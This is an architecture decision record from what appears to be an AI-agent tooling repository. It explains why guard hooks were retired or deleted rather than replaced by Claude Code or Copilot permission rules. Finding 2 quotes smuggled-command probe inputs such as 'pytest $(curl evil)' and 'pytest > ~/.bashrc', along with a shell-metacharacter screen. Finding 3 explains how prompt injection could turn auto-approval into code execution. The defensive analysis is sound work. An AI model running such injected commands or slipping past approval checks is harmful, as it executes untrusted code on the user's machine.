# ADR-085: cross-harness permission-surface asymmetry (#3217, epic #3197)

Records why migrating the two survivor guard hooks to host-native permissions
is not the clean swap #3217 assumed. Status: accepted. D-A is internal-only and
PR #3293 implemented Retirement. D-B was initially keep-as-hook, then explicitly
superseded by deletion after a deeper security review.

## Three verified findings (2026-07-20; 1 and 2 corrected 2026-12-30)

1. **Copilot has no committed command-rule surface; `skill_first_guard`
   self-neutered before retirement.** Copilot CLI now reads a committed
   `.github/copilot/settings.json`, but it holds no command or tool rules. On
   2026-12-30, 1.0.130-18 refused `permissions.allow` and `permissions.deny`
   there; it accepts blocks for URLs, MCP servers, and skills. Upstream request:
   `github/copilot-cli#5297`. The retired `invoke_skill_first_guard.py` returned 0
   when
   `skip_if_consumer_repo("skill-first-guard")` is true (git origin != ai-agents),
   so it enforces ONLY in this repo and ships dead to every consumer. A deny rule
   has no committed target on Copilot; `--deny-tool` and managed settings are not
   repo files, and a skill's `allowed-tools` can only allow. Fix if kept: remove self-neuter + use `_plugin_root`
   (module lines 32-44) for script discovery instead of `project_path/.claude/...`.

2. **Claude `permissions.allow` has no documented equivalent of the
   `test_auto_approval` screen.** The hook rejected 9 metacharacters
   (`;|&<>$` backtick `\n\r`) before pattern matching. The 2026-07-20 text said
   `Bash(pytest *)` would auto-approve `pytest $(curl evil)` and
   `pytest > ~/.bashrc` (risk 7/10). That was wrong for the current version: on
   2026-12-30, Claude Code 2.1.358 (headless, `default` mode, trusted committed
   rule) auto-approved 0 of 10 runs across `$(touch sub-ran)`, the same command
   in backticks, and `>` redirects, and ran the plain command 4 of 4. The
   permissions page covers redirect targets. It does not say how an allow rule
   treats substitution, so a probe result is not a contract. Evidence:
   `.project-toolkit/critique/ADR-085-amendment-2026-12-30-claims-ledger.md`.

3. **A runner name is not a safety boundary.** Exact `pytest`, Pester, and
   package-test commands still execute repository-controlled fixtures, imports,
   plugins, configuration, and scripts. Metacharacter screening protects command
   syntax, not the selected code. Auto-approval therefore grants unprompted
   user-level code execution under prompt injection or an untrusted repository.

## Owner decisions

- D-A: internal-only. PR #3293 selected Retirement, removed the source,
  registrations, generated artifacts, and dedicated tests, and retained
  skill-first as static guidance. Git hooks and CI enforce only the actions
  they observe; they are not raw-command interceptors.
- D-B: delete `test_auto_approval`. Remove its registrations and generated
  Copilot artifacts. Do not replace it with `permissions.allow`. Retain the
  generic PermissionRequest adapter without an active producer.
- D-C (2026-07-22): remove `observation_sync` from the vendored plugin. Its
  basename-only repository identity check allowed a different repository named
  `ai-agents` to execute repository-controlled importer code through an
  installed plugin. Keep the local `.claude/settings.json` registration for the
  canonical repository.

The owner selected deletion after being shown the conflict with the accepted
keep-as-hook decision. ADR-085 and ADR-068 now align.

Any future hook-to-permissions migration must pass three tests: a committed
surface on every target harness, semantic fidelity, and a real safety boundary
in the underlying policy. Portability and fidelity cannot legalize an unsafe
approval rule.

## Reusable process finding
`invoke_adr_review_guard.py` still reads `.project-toolkit/analysis/`, while the adr-review
skill writes accepted-state debate logs to `.project-toolkit/critique/`. PR #3291 fixed
the unrelated-log flaw: the guard now requires an analysis log to name the
staged ADR identifier. The path mismatch remains. ADR-085 passes because its
historical initial debate lives in `analysis/`; a future ADR with only a
`critique/` log can still fail the gate.

## Landed

- PR #3274 added proposed ADR-085 and its initial debate.
- PR #3276 accepted ADR-085 with D-A internal-only and the now-superseded D-B
  keep-as-hook decision.
- PR #3293 implemented D-A Retirement and removed the runtime guard.
- `fix/copilot-hook-contract` carries the D-B deletion amendment, review evidence,
  producer removal, the D-C vendored observation-sync removal, generated
  cleanup, and absence regressions.
- Historical initial debate:
  `.project-toolkit/analysis/ADR-085-permission-surface-debate.md`.
- Superseding security amendment:
  `.project-toolkit/critique/ADR-085-debate-log.md`.
